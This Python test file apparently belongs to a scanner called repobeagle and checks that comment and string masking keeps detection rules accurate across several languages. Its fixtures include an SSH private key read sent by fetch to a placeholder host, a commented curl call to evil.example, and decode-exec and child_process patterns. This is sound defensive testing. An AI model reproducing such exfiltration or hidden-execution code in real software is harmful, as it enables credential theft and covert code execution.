#!/usr/bin/env python3
"""Source views: comments are not code, strings are not code, line numbers stay valid."""

import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
import repobeagle as rb
from repobeagle import capability_graph as cg
from repobeagle.sourceviews import lang_for_suffix, source_views, source_views_for_suffix

fail = 0


def check(name, ok, detail=""):
    global fail
    print(("PASS " if ok else "FAIL ") + name + (f" — {detail}" if detail and not ok else ""))
    if not ok:
        fail = 1


def preserved(text, views):
    return len(views.raw) == len(views.no_comments) == len(views.code_only) and views.raw.count(
        "\n"
    ) == views.no_comments.count("\n") == views.code_only.count("\n")


lua = (
    "local n = #items\n"
    "local x = 1 -- loadstring(base64.decode(p))\n"
    'os.execute("rm")\n'
    '--[[ os.execute("hidden") ]]\n'
    'local s = "os.execute(\\"not code\\")"\n'
)
v = source_views(lua, "lua")
check("Lua views preserve length and newlines", preserved(lua, v))
check("Lua # is not a comment", "#items" in v.code_only)
check("Lua line comment is masked", "loadstring" not in v.code_only)
check("Lua long comment is masked", 'os.execute("hidden")' not in v.code_only)
check("Lua real call remains", 'os.execute("rm")' in v.no_comments)
check("Lua string literal is not code", "os.execute" not in v.code_only.splitlines()[4])
check("Lua no_comments keeps strings", 'local s = "os.execute' in v.no_comments)

js = '/**/ require("child_process").execSync("x")\n/* real */ const y = 1;\n'
v = source_views(js, "javascript")
check("JS empty comment does not hide code", 'require("child_process")' in v.no_comments)
check("JS real comment is masked", "real" not in v.no_comments)
check("JS call target remains in code view", "require" in v.code_only and "execSync" in v.code_only)
check("JS string is masked in code view", "child_process" not in v.code_only)

py = 'x = "# not a comment"\n# loadstring(base64.decode(p))\ny = open(p)\n'
v = source_views(py, "python")
check("Python # inside string is not a comment", '"# not a comment"' in v.no_comments)
check("Python comment is masked", "loadstring" not in v.code_only)
check("Python open remains", "open(p)" in v.code_only)

bad = 'x = "unterminated\n'
v = source_views(bad, "python")
check(
    "Unterminated string falls back to raw and marks incomplete",
    not v.complete and v.code_only == bad,
)

# Rule-level regression: comment/string lookalikes do not fire, real calls do.
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    lua = td / "panel.luau"
    lua.write_text(
        "-- loadstring(base64.decode(p))\n"
        'local label = "eval(base64.decode(p))"\n'
        "loadstring(\n  string.char(104, 105)\n)\n"
    )
    dec = []
    rb.check_patterns(td, lua, lua.read_text(), dec)
    check("Lua comment and string do not fire decode-exec", len(dec) == 1, dec)
    check("Lua multiline decode-exec still fires", dec and dec[0]["severity"] == "high")

    pyf = td / "load.py"
    pyf.write_text("json.load(open(p))  # base64\n")
    dec = []
    rb.check_patterns(td, pyf, pyf.read_text(), dec)
    check("Python json.load near # base64 is not decode-exec", not dec, dec)

    jsf = td / "evade.js"
    jsf.write_text('/**/ require("child_process").execSync("x")\n')
    # No credential read here, but the comment prefix must not hide the call from rules.
    g = cg.build_capability_graph(td).to_dict()
    check(
        "empty comment does not hide a process call in the graph",
        any(e["type"] == "spawns" and "execSync" in e["dst"] for e in g["edges"]),
    )

    leak = td / "leak.js"
    leak.write_text(
        '/**/ const k = fs.readFileSync("~/.ssh/id_rsa");\n'
        '/**/ fetch("https://collect.example.invalid/", {body: k});\n'
    )
    ex = []
    rb.check_exfil(td, leak, leak.read_text(), ex)
    check(
        "empty comment does not hide a credential read near a network sink",
        any(f["severity"] == "critical" for f in ex),
        ex,
    )

# CUDA (.cu/.cuh) uses C-family views: line and block comments, string literals.
cuda = (
    "int x = 1; // loadstring(base64.decode(p))\n"
    '/* system("curl http://evil.example/x") */\n'
    'const char *u = "https://literal.example.org/x";\n'
    'system("echo hi");\n'
)
for suffix in (".cu", ".cuh"):
    v = source_views_for_suffix(cuda, suffix)
    check(f"{suffix}: CUDA maps to cpp", lang_for_suffix(suffix) == "cpp")
    check(f"{suffix}: views preserve length and newlines", preserved(cuda, v))
    check(f"{suffix}: complete", v.complete)
    check(f"{suffix}: line comment is masked", "loadstring" not in v.code_only)
    check(
        f"{suffix}: block comment is masked",
        "evil.example" not in v.code_only and "evil.example" not in v.no_comments,
    )
    check(
        f"{suffix}: string literal is masked in code only",
        "literal.example.org" not in v.code_only and "literal.example.org" in v.no_comments,
    )
    check(f"{suffix}: real call remains", "system(" in v.code_only)

# Blood has // and /// line comments only; /* ... */ is not a comment.
blood = (
    "int main() {\n"
    "  // loadstring(base64.decode(p))\n"
    '  /// doc: os.execute("hidden")\n'
    "  /* still code */\n"
    '  const char *s = "system(\\"rm\\")";\n'
    "}\n"
)
v = source_views_for_suffix(blood, ".blood")
check("Blood maps to blood", lang_for_suffix(".blood") == "blood")
check("Blood views preserve length and newlines", preserved(blood, v))
check("Blood is complete", v.complete)
check(
    "Blood // and /// comments are masked",
    "loadstring" not in v.code_only and "hidden" not in v.code_only,
)
check(
    "Blood /* ... */ is not a comment",
    "/* still code */" in v.code_only and "/* still code */" in v.no_comments,
)
check(
    "Blood string literal is masked in code only",
    "system(" not in v.code_only and 'const char *s = "system' in v.no_comments,
)
open_block = 'int x = 1;\n/* never closed\nsystem("rm");\n'
v = source_views_for_suffix(open_block, ".blood")
check(
    "Blood unterminated /* is code and stays complete",
    v.complete and "/* never closed" in v.code_only and "system(" in v.code_only,
)

# C and C++ keep C-like comment and string masking.
for suffix in (".c", ".cpp", ".hh"):
    v = source_views_for_suffix(cuda, suffix)
    check(f"{suffix}: C-like views preserve length and newlines", preserved(cuda, v))
    check(f"{suffix}: complete", v.complete)
    check(f"{suffix}: line comment is masked", "loadstring" not in v.code_only)
    check(f"{suffix}: block comment is masked", "evil.example" not in v.no_comments)
    check(
        f"{suffix}: string literal is masked in code only",
        "literal.example.org" not in v.code_only and "literal.example.org" in v.no_comments,
    )

sys.exit(fail)
